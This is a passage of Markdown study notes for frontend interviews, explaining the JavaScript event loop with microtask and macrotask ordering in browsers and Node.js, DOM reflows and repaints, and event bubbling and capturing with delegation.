1,5 run synchronously.
3,4 are microtasks (Promise chain).
2 is a macrotask (timer).

---

## **9️⃣ Async/Await Under the Hood**

```js
async function run() {
  console.log("A");
  await null;
  console.log("B");
}
run();
console.log("C");
```

**Output:**
`A → C → B`

### **Reason**

* `await` splits the function.
* Code before `await` runs immediately.
* Code after `await` becomes a **microtask**.

So after the stack empties (`C` runs), the engine runs microtasks (`B`).

---

## **🔟 Microtask Queue Flush Rule**

After every macrotask:

1. Execute all microtasks.
2. If a microtask schedules new microtasks,
   run those too (until empty).
3. Then continue to next macrotask.

That’s why chained Promises run back-to-back, even before timers.

---

## **11️⃣ Node.js Variant (Event Loop Phases)**

Node’s loop has multiple phases:

| Phase                 | What happens                |
| --------------------- | --------------------------- |
| **Timers**            | `setTimeout`, `setInterval` |
| **Pending Callbacks** | System I/O callbacks        |
| **Idle/Prepare**      | Internal use                |
| **Poll**              | New I/O events              |
| **Check**             | `setImmediate` callbacks    |
| **Close Callbacks**   | Sockets/handles cleanup     |

And between **every phase**, Node runs all **microtasks** (`process.nextTick`, Promise jobs).

---

## **12️⃣ Call Stack + Event Loop Interaction**

```
┌───────────────┐       ┌──────────────┐
│   Call Stack  │ <───> │  Event Loop  │
└───────────────┘       └──────────────┘
         │                       │
         │                       ▼
         │             ┌────────────────┐
         │             │  Task Queues   │
         │             │  (Macro/Micro) │
         │             └────────────────┘
         ▼
      Executes
```

**Cycle:**

* Stack executes code.
* Async APIs hand off tasks.
* Stack clears.
* Loop checks microtasks.
* Then macrotasks.
* Repeat forever.

---

## **13️⃣ Blocking the Call Stack**

If you run a heavy synchronous loop,
you block the event loop → no async runs.

```js
setTimeout(() => console.log("timeout"), 0);

for (let i = 0; i < 1e9; i++) {} // heavy sync loop

console.log("done");
```

✅ Output:
`done` → (delay) → `timeout`

Because the loop **blocks** the stack →
event loop can’t push queued callbacks until it’s empty.

---

## **14️⃣ Microtask Inside Macrotask**

```js
setTimeout(() => {
  console.log("A");
  Promise.resolve().then(() => console.log("B"));
}, 0);
```

Output:

```
A
B
```

✅ Inside the timer (a macrotask), a microtask is created.
That microtask runs **immediately after** the timer callback finishes,
before the next macrotask.

---

## **15️⃣ Order Master Table**

| Type                   | Examples                                           | Runs When                    | Priority |
| ---------------------- | -------------------------------------------------- | ---------------------------- | -------- |
| **Sync Code**          | normal JS                                          | immediately                  | Highest  |
| **Microtasks**         | Promise `.then`, `await`, `queueMicrotask`         | after sync, before macrotask | High     |
| **Macrotasks**         | `setTimeout`, `setInterval`, `I/O`, `setImmediate` | after microtasks             | Normal   |
| **Rendering/UI tasks** | repaint, reflow                                    | after macrotasks             | Lowest   |

---

## **16️⃣ Visual Timeline of Full Cycle**

```
┌───────────────────────────────┐
│      1. Call Stack            │
│      → Executes sync code     │
└───────────────────────────────┘
             ↓
┌───────────────────────────────┐
│      2. Microtask Queue       │
│      → Run all queued Promises│
└───────────────────────────────┘
             ↓
┌───────────────────────────────┐
│      3. Macrotask Queue       │
│      → Run next timer / I/O   │
└───────────────────────────────┘
             ↓
      (repeat forever)
```

---

## **17️⃣ Rapid-Fire Q/A**

| Question                                                 | Answer                                       |
| -------------------------------------------------------- | -------------------------------------------- |
| What does Event Loop do?                                 | Keeps checking stack → runs queued tasks     |
| Microtasks vs Macrotasks?                                | Micro run first, macrotasks later            |
| Does async/await use microtasks?                         | Yes (Promises)                               |
| What causes blocking?                                    | Long synchronous code                        |
| Does Promise resolve before setTimeout(0)?               | Always yes                                   |
| How to queue immediate microtask?                        | `queueMicrotask(() => …)`                    |
| In Node, which is faster: setImmediate or setTimeout(0)? | `setImmediate` (next phase, not timer delay) |
| What’s process.nextTick()?                               | Runs microtask **before** Promises in Node   |
| Can microtasks starve macrotasks?                        | Yes, if you keep queuing them recursively    |
| When are rendering tasks done?                           | After microtask queue clears                 |

---

## **18️⃣ Real-world Performance Tip**

Avoid heavy synchronous operations (loops, JSON.parse, crypto) on main thread.
Use:

* Web Workers (browser)
* Worker Threads / child_process (Node)
* Or chunk the work via `setTimeout(fn, 0)` to let event loop breathe.

---

## **19️⃣ Interview Definition**

> “The Event Loop manages async execution in JavaScript.
> The Call Stack runs sync code; async callbacks go to task queues.
> After each macrotask, the event loop executes all microtasks (Promises, awaits).
> Then the next macrotask runs.
> This ensures JS remains non-blocking but still single-threaded.”

---

## **20️⃣ Summary Diagram**

```
          ┌──────────────────────┐
          │     Call Stack       │
          │ (sync execution)     │
          └─────────┬────────────┘
                    │
        ┌───────────▼───────────┐
        │      Event Loop        │
        └───────────┬───────────┘
                    │
  ┌─────────────────┼────────────────┐
  │   Microtask Queue (Promises)     │
  │   Macrotask Queue (Timers, I/O)  │
  └──────────────────────────────────┘
```

✅ Rule of thumb:
→ Stack runs sync.
→ Promises first (micro).
→ Timers next (macro).
→ Repeat.

---


#  The JS Event Loop, Microtasks, and Macrotasks (Everything You Need)



---

## 0) TL;DR (Quick Truths)

* JavaScript runs on **one thread** (per realm) using an **event loop**.
* A single turn does: **run one macrotask → drain all microtasks → render (if needed)**.
* **Microtasks**: `Promise` callbacks, `queueMicrotask`, `MutationObserver`.
  They run **immediately after the current task completes and before the next macrotask**.
* **Macrotasks**: `setTimeout`, `setInterval`, `setImmediate` (Node), `MessageChannel`, DOM events, I/O, network, rendering callbacks, `postMessage`.
* `await` pauses the async function and resumes it as a **microtask**.
* Long synchronous code blocks **freeze** everything until it finishes.
* In browsers: `requestAnimationFrame` fires **before paint** of a frame (separate from microtasks/macrotasks), after microtasks for that frame are drained.
* In Node.js: `process.nextTick` runs **before** regular microtasks; `setImmediate` runs in the **check** phase; timers use the **timers** phase.

---

## 1) Core Definitions

### Call Stack

Where JS executes frames. Only one thread. If the stack is busy, nothing else runs.

### Task (Macrotask)

A unit of work pulled from a **task queue**. Examples:

* Browsers: initial script, user input events, `setTimeout`, `setInterval`, `postMessage`, `MessageChannel`, network/I/O callbacks.
* Node: timers (`setTimeout`/`setInterval`), I/O callbacks, `setImmediate`, close callbacks, etc.

### Microtask

A smaller, high-priority job that must run **to completion before** the loop picks the next task. Examples:

* `Promise` reactions (`.then/.catch/.finally`, `await` continuations)
* `queueMicrotask`
* `MutationObserver` (browser)

### Render Step (Browsers)

After microtasks are drained, the browser may compute styles/layout and **paint**. `requestAnimationFrame` (rAF) callbacks run **just before** paint for that frame.

---

## 2) The Event Loop Cycle (Browser)

```mermaid
flowchart TD
  A[Pick one Macrotask from Queue] --> B[Run it to completion]
  B --> C[Microtask Checkpoint: Drain ALL microtasks]
  C --> D{Needs rendering?}
  D -- Yes --> E[Run requestAnimationFrame callbacks]
  E --> F[Render (layout, paint)]
  D -- No --> G[Skip render]
  F --> H[Next Loop Turn]
  G --> H[Next Loop Turn]
```

Strict order per turn:

1. Run **one** macrotask.
2. **Drain all** microtasks (new microtasks queued during drain are appended and also drained).
3. Run rAF (if it’s a frame) → **Render**.
4. Next macrotask.

---

## 3) The Event Loop Phases (Node.js)

Node uses libuv phases. Conceptually typical order in a turn:

1. **Timers**: `setTimeout`/`setInterval` callbacks due.
2. **Pending Callbacks**: system operations.
3. **Idle/Prepare**: internal.
4. **Poll**: new I/O events; may block waiting for I/O.
5. **Check**: `setImmediate` callbacks.
6. **Close Callbacks**: `socket.on('close')`, etc.

**Microtasks in Node**:

* After each phase, Node performs a **microtask checkpoint**.
* **`process.nextTick` queue runs before Promise microtasks**.
* Then Promise microtasks (`.then/await/queueMicrotask` analog).

**Rule of thumb**:

* `process.nextTick` > Promise microtasks > next phase.
* `setImmediate` fires after poll (in **check** phase), whereas `setTimeout(fn, 0)` fires in **timers** phase on the **next** turn with a floor delay.

---

## 4) Ordering Rules You Must Remember

* **Promise vs setTimeout(0)**: Promise microtask runs first.
* **Multiple `.then`s**: They run in **enqueue order** within the microtask queue.
* **Microtasks are drained completely** before the loop touches another macrotask or paints.
* **`await`** continuation is a microtask (both in browsers and Node).
* **Node-only**: `process.nextTick` runs before Promise microtasks; overuse can starve the event loop.
* **`rAF`** runs just before paint; promises resolve **before** rAF of the same frame if they were queued in time.

---

## 5) Browser Examples (What Prints First?)

### 5.1 Minimal Priority Check

```html
<script>
console.log('A');
setTimeout(() => console.log('timeout'), 0);
Promise.resolve().then(() => console.log('promise'));
console.log('B');
</script>
```

**Output**:

```
A
B
promise
timeout
```

Reason: One macrotask (initial script) runs → microtasks drain (`promise`) → next macrotask (`timeout`).

---

### 5.2 `await` is a Microtask

```html
<script>
async function f() {
  console.log('1');
  await null;
  console.log('2');
}
f();
console.log('3');
</script>
```

**Output**:

```
1
3
2
```

Reason: After `await`, the continuation schedules as a microtask. The script macrotask finishes first, then microtasks.

---

### 5.3 Microtasks Drain Fully

```html
<script>
Promise.resolve().then(() => {
  console.log('m1');
  Promise.resolve().then(() => console.log('m2'));
});
console.log('sync');
</script>
```

**Output**:

```
sync
m1
m2
```

`m2` is enqueued during microtask drain and still runs before the next macrotask.

---

### 5.4 `requestAnimationFrame` vs Microtasks

```html
<script>
Promise.resolve().then(() => console.log('microtask'));
requestAnimationFrame(() => console.log('rAF'));
console.log('sync');
</script>
```

**Typical order in a frame**:

```
sync
microtask
rAF
```

rAF executes before the **paint** of the next frame, after microtasks are settled.

---

### 5.5 `MessageChannel` (Macrotask with Low Latency)

```html
<script>
const ch = new MessageChannel();
ch.port1.onmessage = () => console.log('messagechannel');
ch.port2.postMessage(0);

Promise.resolve().then(() => console.log('microtask'));
setTimeout(() => console.log('timeout'), 0);
console.log('sync');
</script>
```

**Output**:

```
sync
microtask
messagechannel
timeout
```

`MessageChannel` posts a macrotask that often fires earlier than `setTimeout(0)` but still after microtasks.

---

### 5.6 MutationObserver is a Microtask

```html
<div id="x"></div>
<script>
const x = document.getElementById('x');
const mo = new MutationObserver(() => console.log('mo'));
mo.observe(x, { childList: true });

x.append('a');
Promise.resolve().then(() => console.log('p'));
console.log('s');
</script>
```

**Output**:

```
s
mo
p
```

The mutation callback is queued as a microtask and runs before `p` only if enqueued first; ordering among microtasks follows enqueue time. Here DOM mutation occurs during the script macrotask, so `mo` enqueues before the `.then`.

---

## 6) Node.js Examples (What Prints First?)

### 6.1 `process.nextTick` vs Promise vs Timeout

```js
process.nextTick(() => console.log('nextTick'));
Promise.resolve().then(() => console.log('promise'));
setTimeout(() => console.log('timeout'), 0);
console.log('sync');
```

**Output**:

```
sync
nextTick
promise
timeout
```

`nextTick` runs before Promise microtasks. Timeout fires in timers phase of next turn.

---

### 6.2 `setImmediate` vs `setTimeout(0)`

```js
const fs = require('fs');

fs.readFile(__filename, () => {
  setTimeout(() => console.log('timeout'), 0);
  setImmediate(() => console.log('immediate'));
});
```

**Typical**:

```
immediate
timeout
```

After I/O completes, control returns in poll phase; `setImmediate` is scheduled for the **check** phase of the same turn and often beats `setTimeout(0)` which waits for the next **timers** phase.

---

### 6.3 Microtask Checkpoints Between Phases

```js
setImmediate(() => {
  console.log('immediate');
  Promise.resolve().then(() => console.log('promise-after-immediate'));
});
setTimeout(() => {
  console.log('timeout');
  Promise.resolve().then(() => console.log('promise-after-timeout'));
}, 0);
```

**Output**:

```
timeout
promise-after-timeout
immediate
promise-after-immediate
```

Exact ordering of `timeout` vs `immediate` can vary without I/O; with I/O, `immediate` tends to win. After each fires, its Promise microtasks run **before** moving to the next phase.

---

## 7) Common Gotchas (And the Real Fix)

* **Starving the loop with microtasks**: A loop that enqueues new microtasks endlessly prevents rendering and timers. Fix: throttle or hop to a macrotask with `setTimeout`/`MessageChannel`.
* **Heavy sync work**: Blocks UI, drops frames. Fix: chunk work (`setTimeout`/`postMessage`), or use Web Workers.
* **`await` isn’t magic**: It never preempts running code. The current call stack must unwind first.
* **Order assumptions**:

  * Browser: Promise > `setTimeout(0)`.
  * Node: `process.nextTick` > Promise > others; `setImmediate` vs `setTimeout(0)` depends on phase context.
* **`rAF` timing**: Don’t expect rAF during background tabs or when frames are throttled.

---

## 8) Exact Interview Answer

> JavaScript is single-threaded with an event loop. Each turn runs one macrotask, then drains all microtasks, then the browser may render. Promises and `await` continuations are microtasks, so they run before the next timer or I/O callback. In Node, `process.nextTick` runs before Promise microtasks, and `setImmediate` runs in the check phase after I/O.

---

## 9) Rapid-Fire Q/A

* **Q:** Which runs first: `setTimeout(fn, 0)` or `Promise.resolve().then(fn)`?
  **A:** Promise microtask runs first.

* **Q:** Does `await` queue a microtask?
  **A:** Yes. The continuation of the async function is a microtask.

* **Q:** When do microtasks run?
  **A:** After the current task finishes and **before** the next macrotask; drained completely at each checkpoint.

* **Q:** Does long synchronous code block everything?
  **A:** Yes. Nothing else runs until the stack unwinds.

* **Q:** Browser: where does `requestAnimationFrame` fit?
  **A:** After microtasks and before paint in a frame.

* **Q:** Node: `process.nextTick` vs Promise microtasks?
  **A:** `process.nextTick` first.

* **Q:** Node: `setImmediate` vs `setTimeout(0)`?
  **A:** With I/O, `setImmediate` usually runs first (check phase). Without I/O, ordering can vary.

* **Q:** Are MutationObserver callbacks microtasks?
  **A:** Yes (browser).

* **Q:** Is the initial `<script>` execution a macrotask?
  **A:** Yes (browser).

---

## 10) Visual Schedules (ASCII)

### Browser Turn

```
[ Macrotask ] --> [ Microtasks: drain all ] --> [ rAF ] --> [ Render ] --> repeat
```

### Node Turn (Simplified)

```
Timers -> Microtasks -> Pending -> Microtasks -> Poll -> Microtasks -> Check(setImmediate) -> Microtasks -> Close -> Microtasks -> repeat
process.nextTick always before Promise microtasks within each checkpoint
```

---

## 11) Practice Snippets (Predict Output)

### P1

```html
<script>
console.log(1);
setTimeout(() => console.log(2), 0);
Promise.resolve().then(() => console.log(3));
queueMicrotask(() => console.log(4));
console.log(5);
</script>
```

**Answer**:

```
1
5
3
4
2
```

---

### P2

```html
<script>
async function g() {
  console.log('a');
  await Promise.resolve();
  console.log('b');
}
g();
Promise.resolve().then(() => console.log('c'));
console.log('d');
</script>
```

**Answer**:

```
a
d
c
b
```

---

### P3 (Node)

```js
setTimeout(() => console.log('t'), 0);
setImmediate(() => console.log('i'));
Promise.resolve().then(() => console.log('p'));
process.nextTick(() => console.log('n'));
console.log('s');
```

**Answer**:

```
s
n
p
t
i
```

Note: `t` vs `i` can swap without I/O; with I/O `i` tends to precede `t`.

---

## 12) Debugging Checklist

* Expect **all** microtasks to run before any next macrotask.
* For UI jank, inspect long sync tasks and excessive microtasks.
* In Node, verify `nextTick` usage; keep it rare to avoid starvation.
* Use `MessageChannel` or `postMessage` for macrotask-yielding without timer clamping.
* For animation, mutate state → schedule rAF → apply DOM changes in rAF, not in microtasks.

---

## 13) One-Liners You Can Drop in Interviews

* “Promises and `await` are microtasks; timers are macrotasks.”
* “The loop runs: task → microtasks → rAF → paint.”
* “In Node, `nextTick` precedes Promise microtasks; `setImmediate` is in the check phase.”
* “Microtasks drain completely before rendering.”

---

## 14) Final Gotchas Recap

* Microtask loops can starve rendering and timers.
* `await` never interrupts currently executing sync code.
* Don’t rely on `setTimeout(0)` for immediate work; it’s the next macrotask.
* Browser `rAF` doesn’t run if the tab is throttled or offscreen.

---
# ⚙️ **DOM Reflows & Repaints — The Core of Browser Rendering Performance**

If your app feels *laggy*, *janky*, or *slow when animating*, it’s probably because of **too many reflows or repaints**.

This topic is one of the **most important for frontend performance interviews** — especially for React, CSS, and JavaScript optimizations.

Let’s break down the rendering pipeline, internal mechanics, performance traps, and real optimization tactics.

---

## 🧠 1. What Are “Reflow” and “Repaint”?

When you change the DOM or CSS, the browser must **recalculate and re-render** parts of the page.
That process has two main steps:

| Step           | Name                 | Meaning                                                                 |
| -------------- | -------------------- | ----------------------------------------------------------------------- |
| 🧩 **Reflow**  | Layout recalculation | When the browser computes *positions & sizes* of elements               |
| 🎨 **Repaint** | Visual update        | When pixels are *drawn* on the screen (color, background, border, etc.) |

---

## ⚙️ 2. Browser Rendering Pipeline (Simplified)

```
HTML → DOM Tree
CSS → CSSOM Tree
DOM + CSSOM → Render Tree
Render Tree → Layout (Reflow)
Layout → Paint (Repaint)
Paint → Composite (GPU compositing)
```

### Flow:

1. **DOM Construction** — Parse HTML → nodes.
2. **CSSOM Construction** — Parse CSS → styles.
3. **Render Tree** — Combine DOM + CSSOM.
4. **Layout (Reflow)** — Calculate geometry, positions, box dimensions.
5. **Paint (Repaint)** — Draw pixels (colors, borders, text, etc.)
6. **Composite** — Combine layers into the final frame.

---

## 🧩 3. What Is a Reflow (Layout)?

A **reflow** (or **layout**) happens when the browser must **recalculate the positions and dimensions** of elements.

Triggers include:

* Adding/removing elements
* Changing element size, margin, padding
* Changing font size
* Changing window size
* Reading layout properties after DOM updates (forced sync)

### Example:

```js
element.style.width = "500px" // ✅ reflow triggered
```

---

### When You Read Layout After Writing

```js
element.style.width = "200px"
console.log(element.offsetHeight) // ⚠️ Forces reflow
```

Because the browser must ensure layout is up-to-date before returning the value.

---

## 🎨 4. What Is a Repaint?

A **repaint** happens when the browser only needs to **update the appearance** of elements — not their layout.

Triggers include:

* Changing `background-color`
* Changing `visibility`
* Changing `color`
* Changing `outline`

### Example:

```js
element.style.backgroundColor = "red" // ✅ repaint only
```

No geometry change, only visual change.

---

## ⚙️ 5. Relationship Between Reflow & Repaint

| Action                                 | Triggers Reflow? | Triggers Repaint? |
| -------------------------------------- | ---------------- | ----------------- |
| Change geometry (width/height, margin) | ✅                | ✅                 |
| Change color or background             | ❌                | ✅                 |
| Add/remove DOM node                    | ✅                | ✅                 |
| Resize window                          | ✅                | ✅                 |
| Change visibility (visibility:hidden)  | ❌                | ✅                 |
| Change display:none                    | ✅                | ✅                 |
| Change text content                    | ✅                | ✅                 |

**Rule:**

> Every reflow causes a repaint,
> but not every repaint causes a reflow.

---

## ⚙️ 6. Expensive Layout Properties (Forces Reflow)

Accessing these properties **forces the browser to perform layout calculations immediately** (a “forced synchronous reflow”):

| Property / Method             | Description                      |
| ----------------------------- | -------------------------------- |
| `offsetWidth`, `offsetHeight` | Includes padding + border        |
| `clientWidth`, `clientHeight` | Excludes border                  |
| `scrollWidth`, `scrollHeight` | Includes scroll area             |
| `getComputedStyle()`          | Forces recalculation             |
| `getBoundingClientRect()`     | Returns actual position and size |
| `scrollTop`, `scrollLeft`     | Reading triggers layout          |

---

## ⚠️ 7. Example — Forced Reflow Trap

```js
for (let i = 0; i < 1000; i++) {
  box.style.width = `${i}px`
  console.log(box.offsetWidth) // ❌ forces reflow on every iteration
}
```

Browser recalculates layout **1000 times** — kills performance.

✅ Fix (batch changes):

```js
box.style.width = "1000px"
console.log(box.offsetWidth)
```

---

## ⚙️ 8. Layout Thrashing

**Layout thrashing** = alternating between DOM *reads* and *writes* repeatedly.

```js
// ❌ bad
for (let i = 0; i < items.length; i++) {
  items[i].style.height = items[i].offsetHeight + "px"
}
```

This causes **forced reflow per iteration**.

✅ Fix: **Batch reads and writes separately.**

```js
const heights = items.map(el => el.offsetHeight)
items.forEach((el, i) => el.style.height = heights[i] + "px")
```

---

## ⚙️ 9. Minimizing Reflows — Performance Rules

### ✅ Batch DOM Updates

```js
const el = document.getElementById("box")
el.style.width = "100px"
el.style.height = "200px"
el.style.margin = "10px"
// ❌ multiple reflows
```

✅ Better:

```js
el.style.cssText = "width:100px; height:200px; margin:10px;"
```

---

### ✅ Use `classList` Instead of Many Inline Styles

```js
element.classList.add("expanded") // one reflow
```

---

### ✅ DocumentFragment for Bulk Inserts

Instead of inserting nodes one by one:

```js
const frag = document.createDocumentFragment()
for (let i = 0; i < 1000; i++) {
  const div = document.createElement("div")
  frag.appendChild(div)
}
container.appendChild(frag) // ✅ single reflow
```

---

### ✅ Hide Elements During Complex Updates

```js
element.style.display = "none"
// perform 1000 DOM updates
element.style.display = "block"
```

✅ Only 2 reflows — before/after.

---

### ✅ Use CSS Transforms for Animation

Avoid changing **layout properties** like `top`, `left`, `width`, `height`.

Prefer GPU-accelerated **transform** and **opacity**.

```css
/* ✅ smooth (no reflow) */
transform: translateX(50px);
opacity: 0.5;

/* ❌ triggers layout */
left: 50px;
width: 200px;
```

---

### ✅ Debounce Resize / Scroll Handlers

```js
window.addEventListener('resize', debounce(recalculateLayout, 300))
```

Otherwise each pixel resize will trigger a full reflow.

---

## ⚙️ 10. Browser Optimization — Frame Budget

Typical displays run at **60 FPS** → ~16.6ms per frame.

That means all JS + layout + paint + compositing must complete in under **16ms**.

Reflows break this frame budget → **jank** (frame drops).

---

## 🧩 11. Reflow Cost by DOM Depth

The deeper and larger the DOM, the more elements get affected by a layout change.

* Changing a deeply nested node can cause **cascading reflows**.
* Avoid unnecessary nested wrappers or heavy DOM hierarchies.

---

## ⚙️ 12. CSS That Causes Heavy Reflows

Some CSS properties are **layout-triggering**:

| Layout (Reflow)          | Paint Only       | Composite Only |
| ------------------------ | ---------------- | -------------- |
| width, height            | background-color | transform      |
| margin, padding          | color            | opacity        |
| top, left, right, bottom | box-shadow       | filter         |
| font-size                | outline          | will-change    |
| line-height              | border-radius    | translate3d    |

✅ For animations → prefer *composite-only* properties (`transform`, `opacity`).

---

## ⚙️ 13. Tools to Detect Reflows

* **Chrome DevTools → Performance tab**
  → Record → look for **Layout** and **Paint** events.

* **Chrome Rendering tools → Paint flashing**
  (`Ctrl+Shift+P` → “Show paint flashing”)

* **Performance API**

```js
performance.mark('start')
doSomething()
performance.mark('end')
performance.measure('layout', 'start', 'end')
```

---

## ⚙️ 14. Virtual DOM vs Real DOM (React Insight)

| Aspect              | Real DOM                      | Virtual DOM              |
| ------------------- | ----------------------------- | ------------------------ |
| Direct DOM mutation | ✅ Causes reflow/repaint       | ❌ Batched virtually      |
| Rendering frequency | Frequent                      | Minimized (diff + batch) |
| Performance impact  | High                          | Lower                    |
| Example             | `element.style.left = "10px"` | React batch re-render    |

React reduces reflows by batching updates before committing to real DOM.

---

## ⚙️ 15. Reflow Optimization Checklist

✅ Batch DOM reads/writes
✅ Avoid reading layout right after writing it
✅ Use `transform` and `opacity` for animations
✅ Use `requestAnimationFrame()` for visual updates
✅ Minimize CSS recalculations
✅ Avoid complex CSS selectors (`div div ul li span`)
✅ Use `will-change` wisely for GPU hints
✅ Reduce DOM size and nesting
✅ Debounce or throttle scroll/resize/input handlers

---

## ⚙️ 16. Example — requestAnimationFrame Optimization

```js
function animateBox() {
  let pos = 0
  function move() {
    pos += 5
    box.style.transform = `translateX(${pos}px)`
    if (pos < 500) requestAnimationFrame(move)
  }
  requestAnimationFrame(move)
}
```

✅ GPU accelerated
✅ No layout thrashing
✅ Smooth 60 FPS animation

---

## ⚙️ 17. Forced Synchronous Layout (Critical Trap)

This occurs when you **measure layout immediately after mutating DOM**.

```js
el.style.width = "100px"
console.log(el.offsetWidth) // ❌ forces browser to calculate layout *immediately*
```

✅ Solution:

* Avoid reading layout properties right after writes.
* Use `requestAnimationFrame` or microtask delay.

---

## ⚙️ 18. Measuring Impact — Timeline Example

```
[ JS executes ] → [ Recalculate Style ] → [ Layout ] → [ Paint ] → [ Composite ]

Too many “Layout” blocks = frequent reflows.
```

Use Chrome DevTools to visualize these operations.

---

## ⚙️ 19. Rapid Fire (Interview Mode)

| Question                                  | Answer                                    |
| ----------------------------------------- | ----------------------------------------- |
| What is a reflow?                         | Layout recalculation (geometry, position) |
| What is a repaint?                        | Visual update of pixels                   |
| Which is more expensive?                  | Reflow                                    |
| Does every reflow cause repaint?          | Yes                                       |
| Does every repaint cause reflow?          | No                                        |
| Example causing only repaint?             | `background-color`                        |
| Example causing reflow?                   | `width`, `height`, `margin`               |
| How to minimize reflows?                  | Batch DOM updates, use transforms         |
| What is layout thrashing?                 | Repeated read/write forcing reflows       |
| How does React minimize reflows?          | Virtual DOM diffing and batching          |
| What’s “composite-only” property?         | GPU-handled property (transform/opacity)  |
| What’s `will-change` used for?            | Hint browser for optimization             |
| Does `display: none` trigger reflow?      | Yes                                       |
| Does `visibility: hidden` trigger reflow? | No (only repaint)                         |

---

## ⚙️ 20. Final Summary Table

| Type                | Description                    | Trigger Examples                              | Cost   | Fix                                  |
| ------------------- | ------------------------------ | --------------------------------------------- | ------ | ------------------------------------ |
| **Reflow (Layout)** | Recalculate position & size    | width, height, font-size, adding/removing DOM | High   | Batch updates, minimize layout reads |
| **Repaint**         | Redraw visual pixels           | color, background-color, visibility           | Medium | Use GPU-accelerated properties       |
| **Composite**       | Combine layers for final frame | transform, opacity                            | Low    | Use for animations                   |

---

# ⚡ Final Takeaway

✅ **Reflow = layout recalculation (heavy)**
✅ **Repaint = visual update (lighter)**
✅ **Optimize:** batch updates, use `transform/opacity`, minimize DOM thrashing

**Rule of thumb:**

> “If you touch geometry → you pay with reflow.
> If you touch color → you pay with repaint.”

---



# 🔥 **Event Bubbling & Capturing in JavaScript — The Complete Deep-Dive**

If you’ve ever wondered *why your click triggers multiple handlers* or *how event delegation works*,
you’re dealing with the **event propagation model** — **bubbling and capturing**.

This topic is one of the **core JS fundamentals** behind all DOM interactions and interview traps.

Let’s dissect everything — flow, phases, handlers, delegation, stopping, and gotchas.

---

## 🧠 1. What Is Event Propagation?

When an event (like a `click`) happens on an element,
it doesn’t stay there — it **travels through the DOM tree** in a specific order.

This process is called **event propagation**, and it has **3 phases**:

```
1️⃣ Capturing Phase  → From window → down to target
2️⃣ Target Phase     → On the element itself
3️⃣ Bubbling Phase   → From target → up to window
```

---

### Visual Flow:

```
window 
  ↓
document
  ↓
<html>
  ↓
<body>
  ↓
<div>
  ↓
<button> ← target
  ↑
<div>
  ↑
<body>
  ↑
<html>
  ↑
document
  ↑
window
```

---

## ⚙️ 2. Capturing Phase (a.k.a. Trickling Down)

During **capturing**, the event travels **downwards** from the top (`window → target`).

By default, **listeners don’t capture** unless explicitly told to.

```js
element.addEventListener('click', handler, true)
```

The third argument (`true`) activates **capture mode**.

---

### Example:

```html
<div id="outer">
  <button id="inner">Click Me</button>
</div>
```

```js
outer.addEventListener("click", () => console.log("outer capture"), true)
inner.addEventListener("click", () => console.log("inner capture"), true)
```

Clicking `<button>` logs:

```
outer capture
inner capture
```

✅ Capturing → top-down order.

---

## ⚙️ 3. Target Phase

When the event reaches the actual element that triggered it (the **target element**).

Both capturing and bubbling listeners on the target will fire.

```js
inner.addEventListener("click", () => console.log("target phase"))
```

---

## ⚙️ 4. Bubbling Phase (Default Phase)

After reaching the target, the event **bubbles back up** through ancestors.

That’s why a click on a `<button>` can also trigger its parent `<div>` listeners.

```js
outer.addEventListener("click", () => console.log("outer bubble"))
inner.addEventListener("click", () => console.log("inner bubble"))
```

Click `<button>`:

```
inner bubble
outer bubble
```

✅ Bubbling → bottom-up order.

---

## ⚙️ 5. Both Phases in Action

```js
outer.addEventListener("click", () => console.log("outer capture"), true)
outer.addEventListener("click", () => console.log("outer bubble"))
inner.addEventListener("click", () => console.log("inner target"))
```

Click `<button>` logs:

```
outer capture
inner target
outer bubble
```

---

## ⚙️ 6. Default Behavior — Bubbling Only

By default:

```js
element.addEventListener('click', handler)
```

→ Handler fires **in the bubbling phase**.

To catch events during capturing:

```js
element.addEventListener('click', handler, true)
```

Or use `{ capture: true }` for modern syntax.

---

## ⚙️ 7. How to Stop Propagation

Sometimes you don’t want events to bubble further.

### (a) `stopPropagation()`

Stops the event from moving to other elements.

```js
button.addEventListener("click", (e) => e.stopPropagation())
```

---

### (b) `stopImmediatePropagation()`

Stops not only propagation but also **other listeners on the same element**.

```js
button.addEventListener("click", e => {
  console.log("first")
  e.stopImmediatePropagation()
})
button.addEventListener("click", e => console.log("second")) // won’t run
```

---

### (c) `preventDefault()`

Stops the *default action*, not the propagation.

```js
link.addEventListener("click", e => e.preventDefault())
```

Prevents navigation but still bubbles.

---

## ⚙️ 8. Event Object’s Important Properties

| Property           | Description                                                   |
| ------------------ | ------------------------------------------------------------- |
| `target`           | The original element where event occurred                     |
| `currentTarget`    | The element whose listener is currently running               |
| `eventPhase`       | Indicates current phase (1 = capture, 2 = target, 3 = bubble) |
| `bubbles`          | Boolean — does event bubble up                                |
| `cancelable`       | Can you call preventDefault                                   |
| `defaultPrevented` | Whether preventDefault was called                             |

---

### Example:

```js
outer.addEventListener("click", e => {
  console.log("target:", e.target)
  console.log("currentTarget:", e.currentTarget)
})
```

Clicking button inside:

```
target: <button>
currentTarget: <div id="outer">
```

---

## ⚙️ 9. Event Delegation (The Smart Use of Bubbling)

Instead of attaching handlers to 100 child elements,
attach **one listener on their parent** — and detect which child triggered it.

### Example:

```html
<ul id="menu">
  <li>Home</li>
  <li>About</li>
  <li>Contact</li>
</ul>
```

```js
menu.addEventListener("click", (e) => {
  if (e.target.tagName === "LI") {
    console.log("You clicked:", e.target.textContent)
  }
})
```

✅ Only one listener → efficient memory
✅ Works for dynamically added `<li>` too

---

## ⚙️ 10. Bubbling Limitations

Not all events bubble.

| Event                                       | Bubbles? |
| ------------------------------------------- | -------- |
| `click`, `input`, `keydown`, `submit`       | ✅ Yes    |
| `focus`, `blur`, `mouseenter`, `mouseleave` | ❌ No     |

⚠️ `focus` & `blur` don’t bubble — use `focusin` and `focusout` instead.

---

## ⚙️ 11. Passive Listeners (Performance Optimization)

To improve scroll performance:

```js
window.addEventListener('scroll', handler, { passive: true })
```

Prevents blocking the browser from performing default actions.

---

## ⚙️ 12. stopPropagation vs stopImmediatePropagation

| Method                       | Stops Bubbling? | Stops Other Handlers on Same Element? |
| ---------------------------- | --------------- | ------------------------------------- |
| `stopPropagation()`          | ✅ Yes           | ❌ No                                  |
| `stopImmediatePropagation()` | ✅ Yes           | ✅ Yes                                 |

---

## ⚙️ 13. Real-World Example

```html
<div id="card">
  <button id="like">❤️ Like</button>
</div>
```

```js
document.body.addEventListener("click", () => console.log("body"))
card.addEventListener("click", () => console.log("card"))
like.addEventListener("click", (e) => {
  console.log("like")
  e.stopPropagation() // stops bubbling up
})
```

Clicking ❤️ logs:

```
like
```

Without `stopPropagation()`:

```
like
card
body
```

---

